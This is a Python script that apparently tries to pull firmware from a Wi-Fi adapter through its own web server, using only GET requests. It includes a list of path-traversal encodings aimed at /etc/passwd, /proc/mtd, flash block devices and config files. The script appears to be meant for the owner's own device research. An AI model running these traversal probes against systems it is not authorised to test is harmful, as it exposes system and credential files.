#!/usr/bin/env python3
"""Attempt to retrieve files/firmware from the adapter over its own web server.

READ ONLY and SAFE: this makes GET requests only. It never POSTs, and never
touches the endpoints that change the device (downfile, submition, reboot,
factoryreset, setprop, switch_p2p). It cannot flash, reset or brick anything.

It tries three things:
  1. download the web server's known static files,
  2. read getversion.cgi (the one read-only CGI),
  3. test whether the server will hand back on-device files via path traversal
     or absolute paths (/proc/mtd and /dev/mtdblock* would be the flash itself).

Anything the server returns is saved under data/pull-<timestamp>/.
Join the adapter's Wi-Fi (SmartDongle-CFE9) within 30 minutes of starting this.
"""
import argparse, os, subprocess, sys, time, urllib.request

SSID = 'SmartDongle-CFE9'
# GET-only targets. Static files + the read-only CGI, then traversal/abs-path probes.
KNOWN = ['/', '/index.html', '/language.json', '/jszip.min.js', '/giphy.gif',
         '/01.png', '/cgi-bin/getversion.cgi']
# Files that, if the server is misconfigured, would reveal the layout or the flash.
TARGETS = ['/proc/mtd', '/proc/cmdline', '/proc/version', '/etc/passwd',
           '/etc/config.ini', '/usr/data/config.ini', '/usr/bin/sdDongle',
           '/usr/data/lib/sdDongle', '/dev/mtd0', '/dev/mtdblock0', '/dev/mtdblock2']
# Encodings to reach those from the web docroot without changing the device.
def variants(p):
    rel = p.lstrip('/')
    return [p, '/' + '../' * 6 + rel, '/%2e%2e/' * 6 + rel,
            '/..%2f' * 6 + rel, '/cgi-bin/' + '../' * 3 + rel]

def ssid():
    r = subprocess.run(['nmcli', '-t', '-f', 'ACTIVE,SSID', 'dev', 'wifi', 'list', '--rescan', 'no'],
                       capture_output=True, text=True).stdout
    return next((l[4:] for l in r.splitlines() if l.startswith('yes:')), None)

def notify(t):
    try: subprocess.run(['notify-send', 'Adapter file pull', t])
    except OSError: pass

def get(base, path, out, label):
    """One GET. Saves the body if it looks like a real file. Returns a status line."""
    url = base + path
    try:
        req = urllib.request.Request(url, method='GET')  # GET only, never POST
        r = urllib.request.build_opener(urllib.request.ProxyHandler({})).open(req, timeout=10)
        body = r.read(40_000_000)
    except urllib.error.HTTPError as e:
        return f'{e.code:>5}  {path}'
    except OSError as e:
        return f'  err  {path}  ({type(e).__name__})'
    head = body[:16]
    is_html = head.lstrip()[:5].lower() in (b'<!doc', b'<html')
    # The real index page is HTML; a traversal "hit" returning the same page is not a leak.
    if label == 'target' and (is_html or not body):
        return f'{r.status:>5}  {path}  (no file: {"html" if is_html else "empty"})'
    name = (path.strip('/').replace('/', '_').replace('..', 'dd') or 'root') + '.bin'
    with open(os.path.join(out, name), 'wb') as f:
        f.write(body)
    return f'{r.status:>5}  {path}  -> saved {len(body)}B {head.hex()}  *** {label} ***'

def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--test', metavar='HOST:PORT', help='use a test server, skip the Wi-Fi wait')
    ap.add_argument('--out', default='data')
    a = ap.parse_args()
    base = 'http://' + (a.test or '192.168.18.9')
    if not a.test:
        print('waiting up to 30 minutes for', SSID, flush=True)
        stop = time.time() + 1800
        while ssid() != SSID:
            if time.time() > stop:
                print('Never joined', SSID); return 1
            time.sleep(2)
        time.sleep(4)
    out = os.path.normpath(os.path.join(a.out, time.strftime('pull-%Y%m%d-%H%M%S')))
    os.makedirs(out, mode=0o700, exist_ok=True)
    known_hits = target_hits = 0
    print('== known files (expected) ==')
    for p in KNOWN:
        line = get(base, p, out, 'known'); print(line)
        known_hits += '-> saved' in line
    print('\n== probing for on-device files (read-only) ==')
    for t in TARGETS:
        for v in variants(t):
            line = get(base, v, out, 'target')
            if '*** target ***' in line or line.strip().startswith('200'):
                print(line)
            target_hits += '*** target ***' in line
    print(f'\nsaved files in {out}')
    print(f'known web files retrieved: {known_hits}; on-device files exposed: {target_hits}')
    print('*** The server returned on-device file content - inspect the saved files. ***'
          if target_hits else
          'No on-device files were exposed; the server served only its own web content, '
          'so there is no software-only way to pull the firmware over Wi-Fi.')
    if not a.test:
        notify('Finished. You can switch back to your normal Wi-Fi.')
    return 0

if __name__ == '__main__':
    sys.exit(main())
